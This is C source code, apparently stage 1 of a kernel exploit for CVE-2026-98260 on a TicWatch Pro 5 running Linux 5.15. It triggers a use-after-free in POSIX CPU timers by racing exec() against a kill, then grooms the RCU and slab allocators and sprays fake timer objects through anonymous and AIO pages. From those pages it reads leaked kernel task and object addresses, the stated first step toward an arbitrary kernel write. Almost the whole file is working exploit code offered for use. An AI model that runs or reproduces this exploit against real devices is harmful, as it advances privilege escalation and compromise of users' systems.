/*
 * CVE-2026-98260 -- stage 1 for dace (TicWatch Pro 5, 5.15.144-android13).
 *
 * Stage 0 (probe.c) proved the trigger: exec() from a non-leader thread really
 * reaches de_thread().  This file goes one step further and tries to obtain the
 * TWO LEAKS that turn the UAF into an arbitrary write:
 *
 *   1. the task_struct address of the oracle worker that collected our node
 *      (the kernel writes `current` into ctmr->handling)
 *   2. the kernel address of our own sprayed page
 *      (list_del_init() writes &ctmr->elist into elist.next/prev)
 *
 * It stops there.  It never touches cred, never writes to a kernel address of
 * its choosing, and prints LEAK lines only.
 *
 * Every constant below was derived from our own vmlinux.elf plus
 * /proc/slabinfo, NOT copied from the Ubuntu PoC -- the layouts differ:
 *
 *                     dace 5.15.144          Ubuntu 7.0
 *   sizeof(k_itimer)  0x108 (264)            0x180
 *   objs per slab     31 (order-1, 8 KB)     -
 *   it.cpu            0x50                   0xe0
 *   it_lock           0x20                   0x30
 *   it_clock          0x30                   -
 *   cpu.node          0x00 (expires 0x18)    0x00 (expires 0x18)
 *   cpu.head          0x20                   0x20
 *   cpu.elist         0x30                   0x30
 *   cpu.firing        0x40                   0x40
 *   cpu.handling      0x48                   0x48
 *
 * Build: NDK 27.0.12077973, aarch64-linux-android35-clang, -static.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef MFD_CLOEXEC
#define MFD_CLOEXEC 0x0001U
#endif
#ifndef SYS_io_setup
#define SYS_io_setup 0
#endif

/* ---- target geometry (measured, do not guess) ---------------------- */
#define IT_CPU            0x50
#define IT_LOCK           0x20
#define IT_CLOCK          0x30
#define OFF_EXPIRES       (IT_CPU + 0x18)   /* 0x68 */
#define OFF_HEAD          (IT_CPU + 0x20)   /* 0x70 */
#define OFF_ELIST         (IT_CPU + 0x30)   /* 0x80 */
#define OFF_FIRING        (IT_CPU + 0x40)   /* 0x90 */
#define OFF_HANDLING      (IT_CPU + 0x48)   /* 0x98 */
#define OBJECT_SIZE       0x108
#define OBJECTS_PER_SLAB  31
#define SLAB_BYTES        8192

/* ---- trigger ------------------------------------------------------- */
#define VMA_COUNT         50000UL
#define HELPER_STACK      (1UL << 20)
#define LOCKERS           3

/* ---- oracle -------------------------------------------------------- */
#define ORACLE_WORKERS    (14 * 28)
#define ORACLE_BATCH      3
#define ORACLE_CANDIDATE_NS (20ULL * 1000 * 1000)
#define ORACLE_RUN_NS     (80ULL * 1000 * 1000)

/* ---- RCU / slab choreography (7.0-tuned in the PoC; keep as a start) */
#define RCU_RECLAIM_FILLERS 279
#define RCU_BARN_FILLERS    (28 * 10)
#define RCU_RELEASE_RESERVE 120   /* dace: RLIMIT_SIGPENDING=5908 caps live timers */
#define RCU_RELEASE_TIMERS  (RCU_BARN_FILLERS + RCU_RELEASE_RESERVE)
#define RCU_DRAIN_KICK      280
#define SLAB_PADDING_TIMERS 2000
#define SLAB_PADDING_MAX    (400 * 28)
#define DRAIN_POOL_TIMERS   2200
#define PCP_PRIME_PAGES     8192

/* ---- spray --------------------------------------------------------- */
#define ANON_SPRAY_PAGES    64000
#define AIO_SPRAY_PAGES     64000
#define AIO_PREWARM_SMALL   128
#define AIO_PREWARM_LARGE   48

/* Bionic refuses a static arm64 binary whose PT_TLS.p_align < 64 and lld
 * emits 8 unless some TLS object asks for more. */
__attribute__((used, aligned(64))) static __thread volatile char g_tls_pad[64];

typedef unsigned long aio_context_t;

static int verbose = 1;
static int xfer_test;   /* --xfer-test: probe the transfer alone */
#define SAY(...) do { if (verbose) { printf(__VA_ARGS__); fflush(stdout); } } while (0)

/* ------------------------------------------------------------------ */
struct diag {
	volatile int stage;
	volatile int saw_esrch;
	volatile int exec_errno;
	volatile int helper_passes;
	volatile int helper_errno;
	volatile int killer_polls;
};
static struct diag *g_diag;

static char *g_region;
static size_t g_region_len;
static atomic_int g_go, g_ready;
/* The lockers are CLONE_VM children *of the child*, so after the child becomes a
 * zombie they are never reparented to init and keep hammering 50000 mprotects.
 * The parent cannot write the child's private memory, so the stop flag has to
 * live in a MAP_SHARED page allocated before fork(). */
static atomic_int *g_stop_sh;
static atomic_int g_exec_tid;
static atomic_int g_stage1_seen;

static long raw_gettid(void) { return syscall(SYS_gettid); }

static int futex_wait_priv(atomic_int *w, int expect)
{
	return (int)syscall(SYS_futex, (int *)w, 0 /*WAIT*/, expect, NULL, NULL, 0);
}
static void futex_wake_priv(atomic_int *w, int n)
{
	(void)syscall(SYS_futex, (int *)w, 1 /*WAKE*/, n, NULL, NULL, 0);
}

static uint64_t ts_ns(const struct timespec *t)
{
	return (uint64_t)t->tv_sec * 1000000000ULL + (uint64_t)t->tv_nsec;
}

static int pin_cpu(unsigned int cpu)
{
	cpu_set_t avail, set;
	int n = 0, want;
	if (sched_getaffinity(0, sizeof(avail), &avail))
		return -1;
	for (int i = 0; i < CPU_SETSIZE; i++)
		if (CPU_ISSET(i, &avail))
			n++;
	if (!n)
		return -1;
	want = (int)(cpu % (unsigned)n);
	CPU_ZERO(&set);
	n = 0;
	for (int i = 0; i < CPU_SETSIZE; i++) {
		if (!CPU_ISSET(i, &avail))
			continue;
		if (n++ == want) {
			CPU_SET(i, &set);
			break;
		}
	}
	return sched_setaffinity(0, sizeof(set), &set);
}

/* ------------------------------------------------------------------ */
/* trigger (same shape as probe.c, which is already proven)            */
/* ------------------------------------------------------------------ */
static int locker_main(void *unused)
{
	(void)unused;
	while (!atomic_load_explicit(g_stop_sh, memory_order_relaxed)) {
		if (getppid() == 1)
			break;
		if (mprotect(g_region, g_region_len, PROT_NONE))
			g_diag->helper_errno = errno;
		else if (mprotect(g_region, g_region_len, PROT_READ | PROT_WRITE))
			g_diag->helper_errno = errno;
		else
			g_diag->helper_passes++;
	}
	_exit(0);
}

static int killer_main(void *arg);
static pid_t spawn_vm(int (*fn)(void *), int arg)
{
	void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
			MAP_PRIVATE | MAP_ANONYMOUS | MAP_STACK, -1, 0);
	if (st == MAP_FAILED)
		return -1;
	return clone(fn, (char *)st + HELPER_STACK, CLONE_VM | CLONE_FS | SIGCHLD,
		     (void *)(intptr_t)arg);
}

static void *exec_thread(void *arg)
{
	(void)arg;
	sigset_t all;
	struct itimerspec it;
	struct sigevent sev;
	timer_t t;

	sigfillset(&all);
	pthread_sigmask(SIG_BLOCK, &all, NULL);
	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_NONE;
	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t)) {
		g_diag->exec_errno = errno;
		atomic_store(&g_ready, -1);
		return NULL;
	}
	memset(&it, 0, sizeof(it));
	it.it_value.tv_sec = 3600;          /* never fires on its own */
	if (timer_settime(t, 0, &it, NULL)) {
		g_diag->exec_errno = -errno;
		atomic_store(&g_ready, -1);
		return NULL;
	}
	atomic_store(&g_exec_tid, (int)raw_gettid());
	atomic_store(&g_ready, 1);
	while (!atomic_load_explicit(&g_go, memory_order_acquire))
		futex_wait_priv(&g_go, 0);

	char *const argv[] = { (char *)"stage1", (char *)"--reaped", NULL };
	char *const envp[] = { NULL };
	execve("/proc/self/exe", argv, envp);
	g_diag->exec_errno = errno;
	atomic_store(&g_ready, -2);
	return NULL;
}

static int killer_main(void *arg)
{
	int tgid = (int)(intptr_t)arg;
	struct timespec nap = { .tv_nsec = 100000 };
	struct timespec ts;

	for (;;) {
		long tid = atomic_load(&g_exec_tid);
		long rc = tid > 0 ? syscall(SYS_tgkill, tgid, (int)tid, 0) : 0;
		g_diag->killer_polls++;
		if (tid > 0 && rc < 0 && errno == ESRCH) {
			clock_gettime(CLOCK_MONOTONIC, &ts);
			g_diag->saw_esrch = 1;
			break;
		}
		nanosleep(&nap, NULL);
		if (atomic_load(&g_ready) == -1)
			return 0;
	}
	syscall(SYS_tgkill, tgid, tgid, SIGKILL);
	for (;;)
		pause();
	return 0;
}

static int run_target(int memfd)
{
	pthread_t et;
	int tgid;

	g_region_len = VMA_COUNT * 4096UL;
	g_region = mmap(NULL, g_region_len, PROT_READ | PROT_WRITE,
			MAP_SHARED | MAP_NORESERVE, memfd, 0);
	if (g_region == MAP_FAILED)
		return -1;
	for (unsigned long i = 0; i < VMA_COUNT; i++) {
		if (mmap(g_region + i * 4096UL, 4096, PROT_READ | PROT_WRITE,
			 MAP_SHARED | MAP_FIXED, memfd, 0) == MAP_FAILED)
			return -1;
	}
	for (int i = 0; i < LOCKERS; i++)
		if (spawn_vm(locker_main, 0) < 0)
			return -1;
	/* Do not fire exec until a full sweep has completed: firing into a cold
	 * mmap_lock is what makes exec finish before the killer can act. */
	for (int i = 0; i < 5000 && g_diag->helper_passes < 2; i++)
		usleep(1000);
	if (pthread_create(&et, NULL, exec_thread, NULL))
		return -1;
	while (atomic_load(&g_ready) == 0)
		usleep(500);
	if (atomic_load(&g_ready) != 1)
		return -1;
	tgid = getpid();
	if (spawn_vm(killer_main, tgid) < 0)
		return -1;
	atomic_store_explicit(&g_go, 1, memory_order_release);
	futex_wake_priv(&g_go, 0x7fffffff);
	for (;;)
		sched_yield();
	return 0;
}

/* ------------------------------------------------------------------ */
/* oracle                                                             */
/* ------------------------------------------------------------------ */
struct worker {
	pthread_t th;
	unsigned int index;
	atomic_int ready, go, done, stop, stage2_go, stage2_done;
	clockid_t clockid;
	timer_t candidate;
	int has_candidate;
	atomic_int tid;
};

static struct worker g_w[ORACLE_WORKERS];
static unsigned int g_workers;
static sigset_t g_sigset;

static void *worker_main(void *opaque)
{
	struct worker *w = opaque;
	struct timespec start, now;

	pin_cpu(1 + w->index % 3);
	atomic_store_explicit(&w->tid, (int)raw_gettid(), memory_order_release);
	atomic_store_explicit(&w->ready, 1, memory_order_release);
	futex_wake_priv(&w->ready, 1);
	while (!atomic_load_explicit(&w->go, memory_order_acquire) &&
	       !atomic_load_explicit(&w->stop, memory_order_acquire))
		futex_wait_priv(&w->go, 0);
	if (atomic_load_explicit(&w->stop, memory_order_acquire))
		return NULL;

	clock_gettime(CLOCK_THREAD_CPUTIME_ID, &start);
	for (;;) {
		for (volatile unsigned i = 0; i < 4096; i++)
			__asm__ volatile("" ::: "memory");
		if (atomic_load_explicit(&g_stage1_seen, memory_order_acquire))
			break;
		clock_gettime(CLOCK_THREAD_CPUTIME_ID, &now);
		if (ts_ns(&now) - ts_ns(&start) >= ORACLE_RUN_NS)
			break;
	}
	atomic_store_explicit(&w->done, 1, memory_order_release);
	futex_wake_priv(&w->done, 1);
	for (;;)
		futex_wait_priv(&w->stop, 0);
	return NULL;
}

static int setup_oracle(void)
{
	pthread_attr_t attr;

	sigemptyset(&g_sigset);
	sigaddset(&g_sigset, SIGRTMIN + 2);
	if (pthread_sigmask(SIG_BLOCK, &g_sigset, NULL))
		return -1;
	pthread_attr_init(&attr);
	pthread_attr_setstacksize(&attr, 64 * 1024);
	pthread_attr_setguardsize(&attr, 0);

	for (unsigned int i = 0; i < ORACLE_WORKERS; i++) {
		struct worker *w = &g_w[i];
		w->index = i;
		atomic_init(&w->ready, 0);
		atomic_init(&w->go, 0);
		atomic_init(&w->done, 0);
		atomic_init(&w->stop, 0);
		if (pthread_create(&w->th, &attr, worker_main, w))
			return -1;
		g_workers = i + 1;
		while (!atomic_load_explicit(&w->ready, memory_order_acquire))
			futex_wait_priv(&w->ready, 0);
		if (pthread_getcpuclockid(w->th, &w->clockid))
			return -1;
	}
	pthread_attr_destroy(&attr);
	return 0;
}

static int make_timer(clockid_t clk, uint64_t ns, timer_t *out)
{
	struct sigevent sev;
	struct itimerspec its;

	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_NONE;      /* we only need the kernel object */
	if (timer_create(clk, &sev, out))
		return -1;
	memset(&its, 0, sizeof(its));
	its.it_value.tv_sec = (time_t)(ns / 1000000000ULL);
	its.it_value.tv_nsec = (long)(ns % 1000000000ULL);
	if (timer_settime(*out, 0, &its, NULL)) {
		timer_delete(*out);
		return -1;
	}
	return 0;
}

/* ------------------------------------------------------------------ */
/* page template: fake k_itimer at every possible slot in the page     */
/* ------------------------------------------------------------------ */
static unsigned char g_tmpl[4096];
static unsigned char g_used[4096];

static int tmpl_put(unsigned off, const void *src, size_t n)
{
	for (size_t i = 0; i < n; i++) {
		if (g_used[off + i] && g_tmpl[off + i] != ((const unsigned char *)src)[i])
			return -1;
		g_used[off + i] = 1;
		g_tmpl[off + i] = ((const unsigned char *)src)[i];
	}
	return 0;
}

static int build_template(unsigned it_clock_value)
{
	uint64_t z = 0;
	uint32_t lock = 1;            /* qspinlock: 1 == taken, no waiters */
	uint32_t clk = it_clock_value;
	int slots = 0;

	memset(g_tmpl, 0, sizeof(g_tmpl));
	memset(g_used, 0, sizeof(g_used));

	for (unsigned i = 0; i < OBJECTS_PER_SLAB; i++) {
		unsigned o = (i * OBJECT_SIZE) & 0xfff;

		/* An object that starts near the end of the page runs into the
		 * next page; those fields live in the neighbour mapping and we
		 * cannot fill them from here.  Skip and report. */
		if (o + OBJECT_SIZE > 4096)
			continue;
		if (tmpl_put(o + 0x00, &z, 8) ||      /* rb_parent_color */
		    tmpl_put(o + 0x08, &z, 8) ||      /* rb_right */
		    tmpl_put(o + 0x10, &z, 8) ||      /* rb_left */
		    tmpl_put(o + IT_LOCK, &lock, 4) ||
		    tmpl_put(o + IT_CLOCK, &clk, 4) ||
		    tmpl_put(o + OFF_EXPIRES, &z, 8) ||
		    tmpl_put(o + OFF_HEAD, &z, 8) ||
		    tmpl_put(o + OFF_ELIST, &z, 8) ||
		    tmpl_put(o + OFF_ELIST + 8, &z, 8) ||
		    tmpl_put(o + OFF_FIRING, &z, 4) ||
		    tmpl_put(o + OFF_HANDLING, &z, 8))
			return -1;
		slots++;
	}
	return slots;
}

/* ------------------------------------------------------------------ */
/* spray                                                              */
/* ------------------------------------------------------------------ */
struct spray {
	unsigned char *anon;
	size_t anon_len;
	unsigned char *arena;
	size_t arena_len;
	aio_context_t ctx[AIO_SPRAY_PAGES];
	unsigned int nctx;
	unsigned char *pages[ANON_SPRAY_PAGES + AIO_SPRAY_PAGES];
	unsigned int npages;
};

static int aio_setup(aio_context_t *ctx)
{
	return (int)syscall(SYS_io_setup, 1, ctx);
}
static int aio_destroy(aio_context_t ctx)
{
	return (int)syscall(SYS_io_destroy, ctx);
}

static int spray_alloc(struct spray *s)
{
	size_t ring = 4096;
	memset(s, 0, sizeof(*s));

	s->anon_len = (size_t)ANON_SPRAY_PAGES * 4096;
	s->anon = mmap(NULL, s->anon_len, PROT_READ | PROT_WRITE,
		       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (s->anon == MAP_FAILED) {
		s->anon = NULL;
	} else {
		madvise(s->anon, s->anon_len, MADV_NOHUGEPAGE);
		for (unsigned i = 0; i < ANON_SPRAY_PAGES; i++) {
			unsigned char *p = s->anon + (size_t)i * 4096;
			memcpy(p, g_tmpl, 4096);
			s->pages[s->npages++] = p;
		}
	}

	s->arena_len = (size_t)AIO_SPRAY_PAGES * 4096;
	s->arena = mmap(NULL, s->arena_len, PROT_NONE,
			MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (s->arena == MAP_FAILED)
		s->arena = NULL;

	for (unsigned i = 0; s->arena && i < AIO_SPRAY_PAGES; i++) {
		aio_context_t c = 0;
		unsigned char *dst = s->arena + (size_t)i * ring;
		void *m;

		if (aio_setup(&c))
			break;
		if (!i) {
			const uint32_t *r = (const uint32_t *)(uintptr_t)c;
			if (r[4] == 0xa10a10a1u && r[1]) {
				size_t need = 32 + (size_t)32 * r[1];
				if (need > 4096 && need <= (size_t)8 << 20)
					ring = (need + 4095) & ~(size_t)4095;
			}
		}
		m = mremap((void *)(uintptr_t)c, ring, ring,
			   MREMAP_MAYMOVE | MREMAP_FIXED, dst);
		if (m == MAP_FAILED) {
			aio_destroy(c);
			break;
		}
		s->ctx[s->nctx++] = (aio_context_t)(uintptr_t)dst;
		for (unsigned p = 0; p < ring / 4096; p++)
			s->pages[s->npages++] = dst + (size_t)p * 4096;
	}
	for (unsigned i = 0; i < s->npages; i++)
		memcpy(s->pages[i], g_tmpl, 4096);
	return s->npages >= 1024 ? 0 : -1;
}

static void spray_free(struct spray *s)
{
	for (unsigned i = 0; i < s->nctx; i++)
		aio_destroy(s->ctx[i]);
	if (s->arena)
		munmap(s->arena, s->arena_len);
	if (s->anon)
		munmap(s->anon, s->anon_len);
	s->nctx = 0;
	s->npages = 0;
	s->arena = NULL;
	s->anon = NULL;
}

static int aio_prewarm(void)
{
	aio_context_t small[AIO_PREWARM_SMALL], large[AIO_PREWARM_LARGE];
	unsigned ns = 0, nl = 0;

	memset(small, 0, sizeof(small));
	memset(large, 0, sizeof(large));
	for (unsigned i = 0; i < AIO_PREWARM_SMALL; i++) {
		if (aio_setup(&small[i]))
			goto done;
		(void)*(volatile unsigned char *)(uintptr_t)small[i];
		ns++;
	}
	for (unsigned i = 0; i < AIO_PREWARM_LARGE; i++) {
		if (aio_setup(&large[i]))
			goto done;
		(void)*(volatile unsigned char *)(uintptr_t)large[i];
		nl++;
	}
done:
	for (unsigned i = 0; i < ns; i++)
		aio_destroy(small[i]);
	for (unsigned i = 0; i < nl; i++)
		aio_destroy(large[i]);
	SAY("[s1] aio prewarm small=%u large=%u\n", ns, nl);
	return 0;
}

/* ------------------------------------------------------------------ */
static int is_kptr(uint64_t v) { return (v >> 48) == 0xffff && !(v & 7); }

static int prime_pcp(void)
{
	unsigned char *p = mmap(NULL, (size_t)PCP_PRIME_PAGES * 4096,
				PROT_READ | PROT_WRITE,
				MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (p == MAP_FAILED)
		return -1;
	for (unsigned i = 0; i < PCP_PRIME_PAGES; i++)
		p[i * 4096] = 1;
	/* keep it mapped: freeing now would hand the pages straight back */
	return 0;
}

int main(int argc, char **argv)
{
	if (argc > 1 && !strcmp(argv[1], "--reaped"))
		_exit(0);

	setvbuf(stdout, NULL, _IONBF, 0);
	for (int i = 1; i < argc; i++)
		if (!strcmp(argv[i], "--xfer-test"))
			xfer_test = 1;
	SAY("[s1] pid=%d workers=%d obj=0x%x slab=%d/%d%s\n", getpid(),
	    ORACLE_WORKERS, OBJECT_SIZE, OBJECTS_PER_SLAB, SLAB_BYTES,
	    xfer_test ? " [xfer-test]" : "");

	int slots = build_template(3 /* CLOCK_THREAD_CPUTIME_ID */);
	SAY("[s1] template slots=%d (of %d possible)\n", slots,
	    OBJECTS_PER_SLAB);
	if (slots <= 0) {
		SAY("[s1] FATAL: template could not be built\n");
		return 1;
	}

	g_diag = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
		      MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (g_diag == MAP_FAILED)
		return 1;
	g_stop_sh = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
			 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (g_stop_sh == MAP_FAILED)
		return 1;
	atomic_init(g_stop_sh, 0);

	int memfd = syscall(SYS_memfd_create, "s1", MFD_CLOEXEC);
	if (memfd < 0 || ftruncate(memfd, 4096))
		return 1;

	if (setup_oracle())
		SAY("[s1] oracle: %u workers\n", g_workers);

	/* The kill has to land inside mmap_write_lock_killable(); that is a race
	 * and a single attempt is a coin flip.  Retry until de_thread() is
	 * observed (g_diag->saw_esrch), then keep that child as a zombie. */
	pid_t child = -1;
	for (int attempt = 1; attempt <= 5 && child < 0; attempt++) {
		siginfo_t si;
		int got = 0;

		g_diag->saw_esrch = 0;
		g_diag->helper_passes = 0;
		g_diag->exec_errno = 0;
		atomic_store(&g_ready, 0);
		atomic_store(&g_go, 0);
		atomic_store(&g_exec_tid, 0);

		pid_t c = fork();
		if (c < 0)
			return 1;
		if (!c)
			_exit(run_target(memfd) ? 1 : 0);

		for (int i = 0; i < 2000; i++) {
			memset(&si, 0, sizeof(si));
			if (waitid(P_PID, (id_t)c, &si, WEXITED | WNOHANG | WNOWAIT) == 0
			    && si.si_pid == c) {
				got = 1;
				break;
			}
			usleep(50000);
		}
		atomic_store(g_stop_sh, 1);   /* stop the lockers for real */
		SAY("[s1] attempt %d: zombie=%d esrch=%d passes=%d errno=%d\n",
		    attempt, got, g_diag->saw_esrch, g_diag->helper_passes,
		    g_diag->exec_errno);
		if (got && g_diag->saw_esrch) {
			child = c;
			break;
		}
		kill(c, SIGKILL);
		waitpid(c, NULL, 0);
		usleep(300000);
	}
	if (child < 0) {
		SAY("[s1] trigger never reached de_thread in 5 attempts -- abort\n");
		return 3;
	}

	/* ---- RCU grooming so the victim's kfree_rcu actually runs -------- */
	for (int i = 0; i < RCU_RECLAIM_FILLERS; i++) {
		timer_t t;
		if (!make_timer(CLOCK_THREAD_CPUTIME_ID, 3600ULL * 1000000000ULL, &t))
			timer_delete(t);
	}
	usleep(3000000);

	/* ---- 392 candidates; one should reuse the victim's slot ---------- */
	unsigned made = 0;
	for (unsigned i = 0; i < g_workers; i++) {
		if (make_timer(g_w[i].clockid, ORACLE_CANDIDATE_NS, &g_w[i].candidate))
			break;
		g_w[i].has_candidate = 1;
		made++;
	}
	SAY("[s1] candidates=%u\n", made);

	/* ---- reap: this is where the stale node moves -------------------- */
	int st = 0;
	waitpid(child, &st, 0);
	SAY("[s1] reaped (%s)\n", WIFSIGNALED(st) ? "signal" : "exit");

	if (xfer_test) {
		/* Delete every candidate and then drive the workers.  If the node
		 * really moved into a worker's timerqueue, that worker now walks a
		 * freed object -- we either get our handling write into freed slab
		 * memory (harmless) or the kernel trips.  Surviving cleanly means
		 * NO transfer happened, which is a different bug from "the spray
		 * missed the page".  That distinction is the whole point. */
		for (unsigned i = 0; i < g_workers; i++)
			if (g_w[i].has_candidate) {
				timer_delete(g_w[i].candidate);
				g_w[i].has_candidate = 0;
			}
		SAY("[s1] xfer-test: candidates deleted, driving workers\n");
		for (unsigned i = 0; i < g_workers; i++) {
			atomic_store_explicit(&g_w[i].go, 1, memory_order_release);
			futex_wake_priv(&g_w[i].go, 1);
		}
		sleep(20);   /* 392 workers * 80ms CPU / 4 cores ~= 8 s */
		unsigned stuck = 0;
		for (unsigned i = 0; i < g_workers; i++)
			if (!atomic_load_explicit(&g_w[i].done, memory_order_acquire))
				stuck++;
		SAY("[s1] xfer-test SURVIVED: stuck=%u\n", stuck);
		SAY("[s1] VERDICT: no transfer observed (no panic, no stuck worker)\n");
		return 0;
	}

	/* ---- empty the slab and hand it back to the buddy allocator ------ */
	timer_t padding[SLAB_PADDING_MAX];
	unsigned npad = 0;
	for (unsigned i = 0; i < SLAB_PADDING_TIMERS; i++) {
		if (make_timer(CLOCK_THREAD_CPUTIME_ID, 3600ULL * 1000000000ULL,
			       &padding[npad]))
			break;
		npad++;
	}
	SAY("[s1] padding=%u\n", npad);

	timer_t rel[RCU_RELEASE_TIMERS];
	unsigned nrel = 0;
	for (unsigned i = 0; i < RCU_RELEASE_TIMERS; i++) {
		if (make_timer(CLOCK_THREAD_CPUTIME_ID, 3600ULL * 1000000000ULL, &rel[i]))
			break;
		nrel++;
	}
	SAY("[s1] release timers=%u\n", nrel);

	timer_t drain[DRAIN_POOL_TIMERS];
	unsigned ndrain = 0;
	for (unsigned i = 0; i < DRAIN_POOL_TIMERS; i++) {
		if (make_timer(CLOCK_THREAD_CPUTIME_ID, 3600ULL * 1000000000ULL, &drain[i]))
			break;
		ndrain++;
	}
	SAY("[s1] drain pool=%u\n", ndrain);
	aio_prewarm();

	/* staged release, with the same sleeps the PoC uses */
	for (unsigned i = 0; i < RCU_BARN_FILLERS && i < nrel; i++)
		timer_delete(rel[i]);
	usleep(3000000);
	for (unsigned i = RCU_BARN_FILLERS; i + RCU_DRAIN_KICK < nrel; i++)
		timer_delete(rel[i]);
	usleep(3000000);
	for (unsigned i = nrel > RCU_DRAIN_KICK ? nrel - RCU_DRAIN_KICK : 0; i < nrel; i++)
		timer_delete(rel[i]);
	usleep(3000000);

	for (unsigned i = 0; i < g_workers; i++)
		if (g_w[i].has_candidate) {
			timer_delete(g_w[i].candidate);
			g_w[i].has_candidate = 0;
		}
	for (unsigned i = 0; i < npad; i++)
		timer_delete(padding[i]);
	usleep(1000000);

	prime_pcp();
	for (unsigned i = 0; i < ndrain; i++)
		timer_delete(drain[i]);
	usleep(300000);

	/* ---- reclaim the freed slab with pages we can read -------------- */
	struct spray sp;
	if (spray_alloc(&sp)) {
		SAY("[s1] spray failed: pages=%u\n", sp.npages);
		spray_free(&sp);
		return 4;
	}
	SAY("[s1] spray pages=%u (anon=%d aio=%u)\n", sp.npages,
	    ANON_SPRAY_PAGES, sp.nctx);

	/* ---- drive the oracle, look for the handling write -------------- */
	unsigned winner = UINT32_MAX;
	unsigned char *obj = NULL, *elist = NULL;
	uint64_t task = 0, page_kaddr = 0;
	struct timespec t0, now;

	/* Wake every worker at once.  The PoC releases 3 at a time only because
	 * it must name the winner; the two LEAKS do not need that, and doing 131
	 * batches on a watch just burns the clock. */
	for (unsigned i = 0; i < g_workers; i++) {
		atomic_store_explicit(&g_w[i].go, 1, memory_order_release);
		futex_wake_priv(&g_w[i].go, 1);
	}
	clock_gettime(CLOCK_MONOTONIC, &t0);
	for (int spin = 0; spin < 4000 && !task; spin++) {
		for (unsigned i = 0; i < sp.npages && !task; i++) {
			unsigned char *pg = sp.pages[i];
			for (unsigned k = 0; k < OBJECTS_PER_SLAB; k++) {
				unsigned slot = (k * OBJECT_SIZE) & 0xfff;
				uint64_t v;

				if (slot + OBJECT_SIZE > 4096)
					continue;
				memcpy(&v, pg + slot + OFF_HANDLING, 8);
				if (!is_kptr(v))
					continue;
				task = v;
				obj = pg + slot;
				elist = obj + OFF_ELIST;
				SAY("[s1] LEAK task=%016llx slot=0x%x page=%p spin=%d\n",
				    (unsigned long long)task, slot, (void *)pg, spin);
				break;
			}
		}
		if (!task)
			usleep(2000);
		clock_gettime(CLOCK_MONOTONIC, &now);
		if (ts_ns(&now) - ts_ns(&t0) > 90ULL * 1000 * 1000 * 1000)
			break;
	}
	if (!task) {
		SAY("[s1] no handling write found (pages=%u)\n", sp.npages);
		spray_free(&sp);
		return 5;
	}

	{
		unsigned stuck = 0;
		for (unsigned i = 0; i < g_workers; i++)
			if (!atomic_load_explicit(&g_w[i].done, memory_order_acquire))
				stuck++;
		SAY("[s1] workers still blocked on the fake it_lock: %u\n", stuck);
	}

	/* ---- second leak: list_del_init leaves &elist in both links ----- */
	for (int i = 0; i < 3000; i++) {
		uint64_t a, b;
		memcpy(&a, elist + 0, 8);
		memcpy(&b, elist + 8, 8);
		if (a == b && is_kptr(a)) {
			page_kaddr = a;
			break;
		}
		usleep(50);
	}
	if (!page_kaddr) {
		SAY("[s1] handling ok but elist never settled\n");
	} else {
		uint64_t obj_kaddr = page_kaddr - OFF_ELIST;
		SAY("[s1] LEAK elist=%016llx object=%016llx\n",
		    (unsigned long long)page_kaddr, (unsigned long long)obj_kaddr);
		SAY("[s1] page_confirms: kobj&0xfff=0x%llx user&0xfff=0x%llx\n",
		    (unsigned long long)(obj_kaddr & 0xfff),
		    (unsigned long long)((uintptr_t)obj & 0xfff));
		SAY("[s1] STAGE1 OK: task=%016llx object=%016llx\n",
		    (unsigned long long)task, (unsigned long long)obj_kaddr);
	}
	return 0;
}
